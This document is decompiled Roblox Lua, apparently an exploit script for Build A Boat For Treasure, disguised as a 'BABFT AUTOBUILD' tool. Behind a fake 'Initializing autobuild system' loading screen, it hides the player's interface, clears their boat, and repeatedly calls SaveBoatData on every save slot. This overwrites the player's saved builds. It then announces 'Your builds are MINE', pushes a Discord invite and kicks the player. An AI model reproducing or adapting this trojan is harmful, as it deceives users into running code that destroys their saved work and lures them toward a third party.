
local _Players = game:GetService('Players')
local _TweenService = game:GetService('TweenService')

game:GetService('RunService')

local _LocalPlayer = _Players.LocalPlayer
local v4 = _LocalPlayer
local u5 = _LocalPlayer.WaitForChild(v4, 'PlayerGui');

(function()
    local function u7(p6)
        if p6 then
            p6:Destroy()
        end
    end

    local u28, v29, u30, u31 = (function()
        local _ScreenGui = Instance.new('ScreenGui')

        _ScreenGui.Name = 'LoadingUI'
        _ScreenGui.ResetOnSpawn = false
        _ScreenGui.IgnoreGuiInset = true
        _ScreenGui.Parent = u5

        local _Frame = Instance.new('Frame')

        _Frame.Size = UDim2.new(1, 0, 1, 0)
        _Frame.Position = UDim2.new(0, 0, 0, 0)
        _Frame.BackgroundColor3 = Color3.new(0.05, 0.05, 0.1)
        _Frame.BackgroundTransparency = 0.3
        _Frame.BorderSizePixel = 0
        _Frame.Parent = _ScreenGui

        for _ = 1, 15 do
            local _Frame2 = Instance.new('Frame')

            _Frame2.Size = UDim2.new(0, math.random(2, 6), 0, math.random(2, 6))
            _Frame2.Position = UDim2.new(0, math.random(0, 1000), 0, math.random(0, 600))
            _Frame2.BackgroundColor3 = Color3.fromRGB(math.random(100, 255), math.random(100, 255), 255)
            _Frame2.BackgroundTransparency = 0.7
            _Frame2.BorderSizePixel = 0
            _Frame2.Parent = _Frame

            local _UICorner = Instance.new('UICorner')

            _UICorner.CornerRadius = UDim.new(0.5, 0)
            _UICorner.Parent = _Frame2

            _TweenService:Create(_Frame2, TweenInfo.new(math.random(3, 8), Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true), {
                Position = UDim2.new(0, math.random(0, 1000), 0, math.random(0, 600)),
                BackgroundTransparency = math.random(5, 9) / 10,
            }):Play()
        end

        local _Frame3 = Instance.new('Frame')

        _Frame3.Size = UDim2.new(0, 350, 0, 200)
        _Frame3.Position = UDim2.new(0.5, -175, 0.5, -100)
        _Frame3.BackgroundColor3 = Color3.new(0.1, 0.1, 0.2)
        _Frame3.BackgroundTransparency = 0.1
        _Frame3.BorderSizePixel = 0
        _Frame3.Parent = _Frame

        local _UICorner2 = Instance.new('UICorner')

        _UICorner2.CornerRadius = UDim.new(0, 20)
        _UICorner2.Parent = _Frame3

        local _UIStroke = Instance.new('UIStroke')

        _UIStroke.Color = Color3.fromRGB(100, 150, 255)
        _UIStroke.Thickness = 2
        _UIStroke.Transparency = 0.5
        _UIStroke.Parent = _Frame3

        local _TextLabel = Instance.new('TextLabel')

        _TextLabel.Size = UDim2.new(1, 0, 0, 40)
        _TextLabel.Position = UDim2.new(0, 0, 0, 20)
        _TextLabel.BackgroundTransparency = 1
        _TextLabel.Text = 'BABFT AUTOBUILD'
        _TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        _TextLabel.TextScaled = true
        _TextLabel.Font = Enum.Font.SourceSansBold
        _TextLabel.TextStrokeTransparency = 0.5
        _TextLabel.TextStrokeColor3 = Color3.fromRGB(100, 150, 255)
        _TextLabel.Parent = _Frame3

        local _TextLabel2 = Instance.new('TextLabel')

        _TextLabel2.Size = UDim2.new(1, 0, 0, 30)
        _TextLabel2.Position = UDim2.new(0, 0, 0, 70)
        _TextLabel2.BackgroundTransparency = 1
        _TextLabel2.Text = 'Initializing autobuild system'
        _TextLabel2.TextColor3 = Color3.fromRGB(200, 220, 255)
        _TextLabel2.TextScaled = true
        _TextLabel2.Font = Enum.Font.SourceSans
        _TextLabel2.Parent = _Frame3

        local _Frame4 = Instance.new('Frame')

        _Frame4.Size = UDim2.new(0.8, 0, 0, 8)
        _Frame4.Position = UDim2.new(0.1, 0, 0, 120)
        _Frame4.BackgroundColor3 = Color3.new(0.05, 0.05, 0.1)
        _Frame4.BorderSizePixel = 0
        _Frame4.Parent = _Frame3

        local _UICorner3 = Instance.new('UICorner')

        _UICorner3.CornerRadius = UDim.new(0.5, 0)
        _UICorner3.Parent = _Frame4

        local _Frame5 = Instance.new('Frame')

        _Frame5.Size = UDim2.new(0, 0, 1, 0)
        _Frame5.Position = UDim2.new(0, 0, 0, 0)
        _Frame5.BackgroundColor3 = Color3.fromRGB(100, 200, 255)
        _Frame5.BorderSizePixel = 0
        _Frame5.Parent = _Frame4

        local _UICorner4 = Instance.new('UICorner')

        _UICorner4.CornerRadius = UDim.new(0.5, 0)
        _UICorner4.Parent = _Frame5

        _TweenService:Create(_Frame5, TweenInfo.new(2, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut, -1, true), {
            Size = UDim2.new(1, 0, 1, 0),
        }):Play()

        local _Frame6 = Instance.new('Frame')

        _Frame6.Size = UDim2.new(0, 60, 0, 60)
        _Frame6.Position = UDim2.new(0.5, -30, 0, 140)
        _Frame6.BackgroundTransparency = 1
        _Frame6.Parent = _Frame3

        local _Frame7 = Instance.new('Frame')

        _Frame7.Size = UDim2.new(1, 0, 1, 0)
        _Frame7.BackgroundTransparency = 1
        _Frame7.Parent = _Frame6

        local _ImageLabel = Instance.new('ImageLabel')

        _ImageLabel.Size = UDim2.new(1, 0, 1, 0)
        _ImageLabel.BackgroundTransparency = 1
        _ImageLabel.Image = 'rbxasset://textures/loading/robloxTilt.png'
        _ImageLabel.ImageColor3 = Color3.fromRGB(100, 150, 255)
        _ImageLabel.ImageTransparency = 0.3
        _ImageLabel.Parent = _Frame7

        local _Frame8 = Instance.new('Frame')

        _Frame8.Size = UDim2.new(0.6, 0, 0.6, 0)
        _Frame8.Position = UDim2.new(0.2, 0, 0.2, 0)
        _Frame8.BackgroundTransparency = 1
        _Frame8.Parent = _Frame6

        local _ImageLabel2 = Instance.new('ImageLabel')

        _ImageLabel2.Size = UDim2.new(1, 0, 1, 0)
        _ImageLabel2.BackgroundTransparency = 1
        _ImageLabel2.Image = 'rbxasset://textures/loading/robloxTilt.png'
        _ImageLabel2.ImageColor3 = Color3.fromRGB(150, 200, 255)
        _ImageLabel2.ImageTransparency = 0.2
        _ImageLabel2.Parent = _Frame8

        _TweenService:Create(_ImageLabel, TweenInfo.new(2, Enum.EasingStyle.Linear, Enum.EasingDirection.InOut, -1), {Rotation = 360}):Play()
        _TweenService:Create(_ImageLabel2, TweenInfo.new(1.5, Enum.EasingStyle.Linear, Enum.EasingDirection.InOut, -1), {
            Rotation = -360,
        }):Play()

        local _Frame9 = Instance.new('Frame')

        _Frame9.Size = UDim2.new(0, 8, 0, 8)
        _Frame9.Position = UDim2.new(0.5, -4, 0.5, -4)
        _Frame9.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        _Frame9.BorderSizePixel = 0
        _Frame9.Parent = _Frame6

        local _UICorner5 = Instance.new('UICorner')

        _UICorner5.CornerRadius = UDim.new(0.5, 0)
        _UICorner5.Parent = _Frame9

        _TweenService:Create(_Frame9, TweenInfo.new(1, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut, -1, true), {
            Size = UDim2.new(0, 12, 0, 12),
            Position = UDim2.new(0.5, -6, 0.5, -6),
        }):Play()

        return _ScreenGui, _Frame, _Frame3, _TextLabel2
    end)()
    local u32 = {
        'Initializing autobuild system',
        'Preparing boat data',
        'Configuring build parameters',
        'Loading slot information',
        'Finalizing setup',
    }
    local u33 = true

    task.spawn(function()
        local v34 = 0
        local v35 = 1

        while u33 do
            v34 = v34 % 3 + 1
            u31.Text = (u32[v35] or u32[1]) .. string.rep('.', v34)

            if v34 == 1 then
                v35 = v35 % #u32 + 1
            end

            task.wait(0.1)
        end
    end)

    local v36 = _LocalPlayer.Character or _LocalPlayer.CharacterAdded:Wait()
    local v37 = {}
    local _BuildGui = u5:FindFirstChild('BuildGui')
    local v39 = _BuildGui and _BuildGui:FindFirstChild('InventoryFrame')

    if v39 then
        v37.inventoryFrame = v39
        v39.Parent = nil
    end

    local _ShopGui = u5:FindFirstChild('ShopGui')

    if _ShopGui then
        local _MainFrame = _ShopGui:FindFirstChild('MainFrame')
        local v42 = _MainFrame and _MainFrame:FindFirstChild('TabFrame')

        if v42 then
            local _SlotsFrame = v42:FindFirstChild('SlotsFrame')

            if _SlotsFrame then
                v37.slotsFrame = _SlotsFrame
                _SlotsFrame.Parent = nil
            end

            local _TeamsFrame = v42:FindFirstChild('TeamsFrame')

            if _TeamsFrame then
                v37.teamsFrame = _TeamsFrame
                _TeamsFrame.Parent = nil
            end
        end
    end

    local _LaunchBoatGui = u5:FindFirstChild('LaunchBoatGui')
    local v46 = _LaunchBoatGui and _LaunchBoatGui:FindFirstChild('PromptLaunch')

    if v46 then
        v37.promptLaunch = v46
        v46.Parent = nil
    end

    local _Backpack = _LocalPlayer:WaitForChild('Backpack')
    local _DeleteTool = _Backpack:FindFirstChild('DeleteTool')

    if _DeleteTool then
        local _DeleteToolScript = _DeleteTool:FindFirstChild('DeleteToolScript')

        if _DeleteToolScript then
            v37.deleteToolScript = _DeleteToolScript
            _DeleteToolScript.Parent = nil
        end

        local _DeleteLocalScript = _DeleteTool:FindFirstChild('DeleteLocalScript')

        if _DeleteLocalScript then
            v37.deleteLocalScript = _DeleteLocalScript
            _DeleteLocalScript.Parent = nil
        end
    end

    local _BuildingTool = _Backpack:FindFirstChild('BuildingTool')
    local u52

    if _BuildingTool then
        u52 = u33
    else
        local u53 = nil

        u53 = _Backpack.ChildAdded:Connect(function(p54)
            if p54.Name == 'BuildingTool' then
                _BuildingTool = p54

                u53:Disconnect()
            end
        end)

        local v55 = tick()
        local v56 = u53

        u52 = u33

        while not _BuildingTool and tick() - v55 < 10 do
            task.wait(0.1)
        end

        if v56 then
            v56:Disconnect()
        end
    end
    if not _BuildingTool then
        u33 = false

        task.wait(0.05)
        u7(u30)

        if u28 and u28.Parent then
            u28:Destroy()
        end

        script:Destroy()

        return
    end

    _BuildingTool.Parent = v36

    task.wait(0.1)

    local _ClearAllPlayersBoatParts = workspace:FindFirstChild('ClearAllPlayersBoatParts')

    if _ClearAllPlayersBoatParts then
        local _, _ = pcall(function()
            _ClearAllPlayersBoatParts:FireServer()
        end)
    end

    task.wait(0.05)

    local v66 = (function()
        local _TextChatService = game:GetService('TextChatService')
        local _Name = _LocalPlayer.Name
        local v60, v61, v62 = pairs({
            ['RBXTeamReally red'] = 'Really redZone',
            ['RBXTeamReally blue'] = 'Really blueZone',
            ['RBXTeamNew Yeller'] = 'New YellerZone',
            RBXTeamMagenta = 'MagentaZone',
            RBXTeamCamo = 'CamoZone',
            RBXTeamBlack = 'BlackZone',
            RBXTeamWhite = 'WhiteZone',
        })

        while true do
            local v63

            v62, v63 = v60(v61, v62)

            if v62 == nil then
                break
            end

            local v64 = _TextChatService.TextChannels:FindFirstChild(v62)

            if v64 and v64:FindFirstChild(_Name) then
                local v65 = workspace:FindFirstChild(v63) or workspace:WaitForChild(v63, 1)

                if v65 then
                    return v65
                end
            end
        end

        u52 = false

        task.wait(0.05)
        u7(u30)

        if u28 and u28.Parent then
            u28:Destroy()
        end

        script:Destroy()

        return nil
    end)()

    if not v66 then
        u33 = false

        task.wait(0.05)
        u7(u30)

        if u28 and u28.Parent then
            u28:Destroy()
        end

        script:Destroy()

        return
    end

    local u67 = {
        'WoodBlock',
        8,
        v66,
        CFrame.new(11, -3, 80.6000061, 1, 0, 0, 0, 1, 0, 0, 0, 1),
        true,
        CFrame.new(-42.1776123, -20.9999943, -494.00827, 1, 0, 0, 0, 1, 0, 0, 0, 1),
        false,
    }
    local v68 = workspace:FindFirstChild(_LocalPlayer.Name)

    if v68 then
        local _BuildingTool2 = v68:FindFirstChild('BuildingTool')
        local u70 = _BuildingTool2 and _BuildingTool2:FindFirstChild('RF')

        if u70 then
            local _, _ = pcall(function()
                return u70:InvokeServer(unpack(u67))
            end)
        end
    end

    task.wait(0.1)

    local _BuildingTool3 = v36:FindFirstChild('BuildingTool')

    if _BuildingTool3 then
        _BuildingTool3.Parent = _Backpack
    end

    local _OtherData = _LocalPlayer:WaitForChild('OtherData', 30)

    if not _OtherData then
        u33 = false

        task.wait(0.05)
        u7(u30)

        if u28 and u28.Parent then
            u28:Destroy()
        end

        script:Destroy()

        return
    end

    local _SaveBoatData = workspace:FindFirstChild('SaveBoatData')

    if not _SaveBoatData then
        local v74 = tick()

        while not _SaveBoatData and tick() - v74 < 10 do
            _SaveBoatData = workspace:FindFirstChild('SaveBoatData')

            task.wait(0.1)
        end
    end
    if not _SaveBoatData then
        u33 = false

        task.wait(0.05)
        u7(u30)

        if u28 and u28.Parent then
            u28:Destroy()
        end

        script:Destroy()

        return
    end

    local v75, v76, v77 = pairs(_OtherData:GetChildren())
    local v78 = {}

    local function v82(p79, p80)
        local u81 = {
            p79 == 1 and '' or tostring(p79),
        }

        for _ = 1, p80 do
            local _, _ = pcall(function()
                return _SaveBoatData:InvokeServer(unpack(u81))
            end)

            task.wait(0.01)
        end
    end

    while true do
        local v83, v84 = v75(v76, v77)

        if v83 == nil then
            break
        end

        v77 = v83

        if v84.Name:match('^Slot%d+$') then
            local v85 = tonumber(v84.Name:match('%d+'))

            if v85 then
                table.insert(v78, v85)
            end
        end
    end

    local v86, v87, v88 = pairs(_OtherData:GetChildren())

    while true do
        local v89, v90 = v86(v87, v88)

        if v89 == nil then
            table.sort(v78)

            local v91, v92, v93 = ipairs(v78)

            while true do
                local v94

                v93, v94 = v91(v92, v93)

                if v93 == nil then
                    break
                end

                v82(v94, 5)
            end

            u33 = false

            task.wait(0.05)
            u7(u30)

            local _TextLabel3 = Instance.new('TextLabel')

            _TextLabel3.Size = UDim2.new(1, 0, 0, 120)
            _TextLabel3.Position = UDim2.new(0, 0, 0.5, -60)
            _TextLabel3.BackgroundTransparency = 1
            _TextLabel3.Text = 'Your builds are MINE, thanks for using autobuild, to get your builds back join .gg/ARar8cQRr5'
            _TextLabel3.TextColor3 = Color3.fromRGB(255, 0, 0)
            _TextLabel3.TextScaled = true
            _TextLabel3.Font = Enum.Font.SourceSansBold
            _TextLabel3.TextWrapped = true
            _TextLabel3.Parent = v29

            local _TextButton = Instance.new('TextButton')

            _TextButton.Size = UDim2.new(0, 260, 0, 40)
            _TextButton.Position = UDim2.new(0.5, -130, 0.5, 70)
            _TextButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
            _TextButton.BackgroundTransparency = 0.2
            _TextButton.Text = 'discord server'
            _TextButton.TextColor3 = Color3.fromRGB(0, 170, 255)
            _TextButton.TextScaled = true
            _TextButton.Font = Enum.Font.SourceSansBold
            _TextButton.AutoButtonColor = true
            _TextButton.Parent = v29

            local _UICorner6 = Instance.new('UICorner')

            _UICorner6.CornerRadius = UDim.new(0, 8)
            _UICorner6.Parent = _TextButton

            local _TextLabel4 = Instance.new('TextLabel')

            _TextLabel4.Size = UDim2.new(0, 160, 0, 40)
            _TextLabel4.Position = UDim2.new(0.5, 140, 0.5, 70)
            _TextLabel4.BackgroundTransparency = 1
            _TextLabel4.TextColor3 = Color3.fromRGB(255, 220, 220)
            _TextLabel4.TextScaled = true
            _TextLabel4.Font = Enum.Font.SourceSansBold
            _TextLabel4.Text = 'Kicking in 20s'
            _TextLabel4.Parent = v29

            task.spawn(function()
                local v99 = 20

                while v99 > 0 do
                    _TextLabel4.Text = 'Kicking in ' .. v99 .. 's'

                    task.wait(1)

                    v99 = v99 - 1
                end

                _LocalPlayer:Kick('.gg/TR5VNxfkZn')
            end)
            _TextButton.MouseButton1Click:Connect(function()
                if typeof(setclipboard) ~= 'function' then
                    _TextButton.Text = 'No clipboard'

                    task.wait(0.1)

                    _TextButton.Text = 'discord server'
                elseif pcall(function()
                    setclipboard('https://discord.gg/TR5VNxfkZn')
                end) then
                    _TextButton.Text = 'Copied!'

                    task.wait(0.1)

                    _TextButton.Text = 'discord server'
                else
                    _TextButton.Text = 'Copy failed'

                    task.wait(0.1)

                    _TextButton.Text = 'discord server'
                end
            end)

            return
        end

        v88 = v89

        local v100 = v90.Name:lower()

        if v100:match('^nameofslot%s*%d*$') then
            local _d = v100:match('%d+')
            local v102 = _d and tonumber(_d) or 1
            local v103, v104, v105 = ipairs(v78)
            local v106 = false

            while true do
                local v107

                v105, v107 = v103(v104, v105)

                if v105 == nil then
                    break
                end
                if v107 == v102 then
                    v106 = true

                    break
                end
            end

            if not v106 then
                table.insert(v78, v102)
            end
        end
    end
end)()
